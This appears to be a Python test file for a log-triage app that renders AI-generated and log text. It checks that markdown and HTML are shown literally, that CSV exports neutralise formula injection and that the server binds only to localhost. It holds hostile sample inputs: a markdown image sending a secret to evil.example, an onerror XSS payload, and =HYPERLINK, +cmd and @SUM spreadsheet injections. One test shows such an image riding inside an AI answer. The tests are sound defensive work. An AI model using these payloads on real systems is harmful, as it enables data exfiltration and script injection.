"""Text from logs, files and Gemini is shown as written, exports carry no formula, and both programs use the same users file."""

from __future__ import annotations

import ast
import io
import json
import os
import sys
import tempfile
import tomllib
import unittest
from pathlib import Path
from unittest import mock

import pandas as pd
from markdown_it import MarkdownIt

ROOT = Path(__file__).resolve().parents[1]
sys.path[:0] = [str(ROOT), str(ROOT / "tests")]
from app.views import network_flow_view as page  # noqa: E402
from app.views import ui  # noqa: E402
from src.ai.grounding_verifier_v2 import verify_grounded_response_v2  # noqa: E402
from src.ai.prompt_builder_v2 import build_grounded_prompt_v2  # noqa: E402
from src.security import access  # noqa: E402
from test_grounding_verifier_v2 import LOGS, TECHNIQUES, response  # noqa: E402

HOSTILE = ("![x](https://evil.example/a.png?d=secret)", "[open](https://evil.example)", "<img src=x onerror=alert(1)>", "<https://evil.example>", "![a][b]\n\n[b]: https://evil.example/p.png",
           "**bold** `code` $x$ :red[no]")


def tags(markdown: str) -> str:
    return MarkdownIt("commonmark", {"html": True}).render(markdown)


class TestShownAsWritten(unittest.TestCase):
    def test_no_picture_link_or_markup_is_left(self):
        for text in HOSTILE:
            shown = tags(ui.literal(text))
            for tag in ("<img", "<a ", "<strong", "<code", "<h1"):
                self.assertNotIn(tag, shown, text)
        self.assertIn("<img", tags(HOSTILE[0]))  # the same text without the helper loads the picture
        self.assertIn("A plain sentence with 10.0.0.1", tags(ui.literal("A plain sentence with 10.0.0.1")))

    def test_the_verifier_alone_does_not_stop_a_picture_in_an_answer(self):
        """So the page has to: the answer below is well formed and cites real lines."""
        answer = response()
        answer["summary_claims"][0]["text"] += " " + HOSTILE[0]
        bundle = build_grounded_prompt_v2(title="t", category="c", log_source="s", logs=LOGS, retrieved_techniques=TECHNIQUES)
        verdict = verify_grounded_response_v2(answer, log_evidence=bundle["log_evidence"], retrieved_candidates=bundle["retrieved_candidates"], local_corpus_ids={"T1059.001"})
        self.assertNotEqual(verdict["status"], "REJECTED")
        report = {"generation": {"status": verdict["status"], "response_text": json.dumps(answer), "verifier": {"flags": verdict["flags"]}}}
        with mock.patch.object(page, "st") as st:
            page._render_generation(report)
        drawn = [str(call.args[0]) for call in st.markdown.call_args_list]
        self.assertTrue(any("evil" in text for text in drawn))  # the sentence is shown
        self.assertFalse(any("<img" in tags(text) for text in drawn))  # the picture is not loaded

    def test_every_page_uses_the_safe_export(self):
        for path in (ROOT / "app").rglob("*.py"):
            tree = ast.parse(path.read_text(encoding="utf-8-sig"))
            direct = [n.lineno for n in ast.walk(tree) if isinstance(n, ast.Attribute) and n.attr == "to_csv"]
            self.assertLessEqual(len(direct), 1 if path.name == "ui.py" else 0, f"{path.name}: use ui.csv_bytes, lines {direct}")


class TestExport(unittest.TestCase):
    def test_text_cannot_start_a_formula_and_numbers_stay(self):
        frame = pd.DataFrame({"title": ['=HYPERLINK("http://evil","x")', "+cmd", "-2", "-", "@SUM(A1)", "\t=1", "fine = ok", None], "n": [-1.5, 2, 3, 4, 5, 6, 7, 8]})
        lines = ui.csv_bytes(frame).decode("utf-8").splitlines()
        self.assertTrue(lines[1].startswith('"\'=HYPERLINK'))
        self.assertEqual([line.split(",")[0] for line in lines[2:]], ["'+cmd", "-2", "-", "'@SUM(A1)", "\t'=1", "fine = ok", ""])
        self.assertTrue(lines[1].endswith(",-1.5"))
        self.assertEqual(ui.csv_bytes(pd.DataFrame({"=1+1": ["a"]})).decode("utf-8").splitlines()[0], "'=1+1")

    def test_a_formula_cannot_hide_after_a_separator(self):
        def cell(text):
            return pd.read_csv(io.BytesIO(ui.csv_bytes(pd.DataFrame({"title": [text]}))))["title"][0]

        self.assertEqual(cell("login;=1+2"), "login;'=1+2")
        self.assertEqual(cell("one line\n@SUM(A1)"), "one line\n'@SUM(A1)")
        self.assertEqual(cell("\n=1+2"), "\n'=1+2")
        self.assertEqual(cell('a;"=1+2"'), "a;\"'=1+2\"")
        self.assertEqual(cell("80 - 443; port scan, 3 + 4"), "80 - 443; port scan, 3 + 4")


class TestUsersFile(unittest.TestCase):
    def test_adding_a_user_writes_where_the_app_reads(self):
        with tempfile.TemporaryDirectory() as folder, mock.patch.dict(os.environ, {"TRIAGEMIND_USERS_FILE": str(Path(folder, "users.json"))}):
            access.save_user("ana", "a long password", "viewer")
            self.assertEqual(access.load_users()["ana"]["role"], "viewer")
            self.assertEqual(access.users_file(), Path(folder, "users.json"))


class TestServer(unittest.TestCase):
    def test_only_this_computer_can_open_the_app(self):
        settings = tomllib.loads(Path(__file__).resolve().parents[1].joinpath(".streamlit/config.toml").read_text(encoding="utf-8"))
        self.assertEqual(settings["server"]["address"], "127.0.0.1")
        self.assertNotIn(False, [settings["server"].get(name, True) for name in ("enableXsrfProtection", "enableCORS")])


if __name__ == "__main__":
    unittest.main()
